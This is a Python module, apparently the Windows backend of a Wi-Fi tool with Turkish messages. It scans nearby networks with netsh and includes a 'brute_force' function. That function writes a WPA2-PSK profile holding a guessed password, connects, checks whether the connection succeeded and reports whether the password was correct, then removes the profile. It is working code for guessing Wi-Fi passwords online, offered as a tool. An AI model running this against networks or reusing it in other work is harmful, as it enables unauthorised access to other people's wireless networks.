import atexit
import re
import time
import tempfile
import xml.sax.saxutils
from pathlib import Path
from typing import List, Tuple
from wifi.base import WifiNetwork, _run


def _cleanup_profile(path: Path):
    try:
        path.unlink(missing_ok=True)
    except Exception:
        pass


def scan() -> List[WifiNetwork]:
    code, out, err = _run(["netsh", "wlan", "show", "networks", "mode=bssid"], timeout=15)
    if code != 0:
        if "Wireless AutoConfig Service" in err or "wired" in err.lower() or "not running" in err.lower():
            raise RuntimeError("WLAN servisi calismiyor. 'netsh wlan start hostednetwork' veya servislerden baslatin.")
        raise RuntimeError(f"WiFi tarama basarisiz: {err or out}")
    return _parse_windows_scan(out)


def _parse_windows_scan(output: str) -> List[WifiNetwork]:
    networks = []
    current_ssid = ""
    current_auth = ""
    current_enc = ""
    for line in output.splitlines():
        line = line.strip()
        if not line:
            continue
        ssid_m = re.match(r'^SSID\s+\d+\s*:\s*(.+)$', line, re.IGNORECASE)
        if ssid_m:
            current_ssid = ssid_m.group(1).strip()
            continue
        auth_m = re.match(r'^Authentication\s*:\s*(.+)$', line, re.IGNORECASE)
        if auth_m:
            current_auth = auth_m.group(1).strip()
            continue
        enc_m = re.match(r'^Encryption\s*:\s*(.+)$', line, re.IGNORECASE)
        if enc_m:
            current_enc = enc_m.group(1).strip()
            continue
        bssid_m = re.match(r'^BSSID\s+\d+\s*:\s*([0-9a-fA-F:]+)$', line)
        if bssid_m:
            bssid = bssid_m.group(1).strip().lower()
            nw = WifiNetwork(ssid=current_ssid, bssid=bssid,
                             security=f"{current_auth} / {current_enc}" if current_enc else current_auth)
            networks.append(nw)
            continue
        if bssid_m is None and networks:
            sig_m = re.match(r'^Signal\s*:\s*(\d+)%?', line, re.IGNORECASE)
            if sig_m:
                networks[-1].signal = int(sig_m.group(1))
                continue
            ch_m = re.match(r'^Channel\s*:\s*(\d+)', line, re.IGNORECASE)
            if ch_m:
                networks[-1].channel = int(ch_m.group(1))
                continue
            radio_m = re.match(r'^Radio type\s*:\s*(.+)$', line, re.IGNORECASE)
            if radio_m:
                networks[-1].band = radio_m.group(1).strip()
                continue
    return networks


def brute_force(ssid: str, password: str, timeout: float = 10) -> Tuple[bool, str]:
    escaped_ssid = xml.sax.saxutils.escape(ssid)
    escaped_password = xml.sax.saxutils.escape(password)

    profile_xml = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{escaped_ssid}</name>
    <SSIDConfig>
        <SSID><name>{escaped_ssid}</name></SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{escaped_password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""

    profile_path = Path(tempfile.gettempdir()) / f"_netw_pwn_{hash(ssid) & 0xFFFF:04x}.xml"
    profile_path.write_text(profile_xml, encoding="utf-8")
    atexit.register(_cleanup_profile, profile_path)

    try:
        code, out, err = _run(["netsh", "wlan", "add", "profile", f"filename={profile_path}"], timeout=5)
        if code != 0:
            return False, f"Profil eklenemedi: {err}"
        code, out, err = _run(["netsh", "wlan", "connect", f"name={ssid}"], timeout=5)
        if code != 0:
            _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
            return False, f"Baglanilamadi: {err}"
        time.sleep(3)
        code, out, err = _run(["netsh", "wlan", "show", "interfaces"], timeout=5)
        if code == 0:
            for line in out.splitlines():
                if "State" in line and "connected" in line.lower():
                    if ssid.lower() in out.lower():
                        _run(["netsh", "wlan", "disconnect"], timeout=5)
                        _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
                        profile_path.unlink(missing_ok=True)
                        return True, "Baglanti basarili - parola dogru"
            _run(["netsh", "wlan", "disconnect"], timeout=5)
        _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
        profile_path.unlink(missing_ok=True)
        return False, "Kimlik dogrulama basarisiz"
    except Exception as e:
        _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
        profile_path.unlink(missing_ok=True)
        return False, str(e)
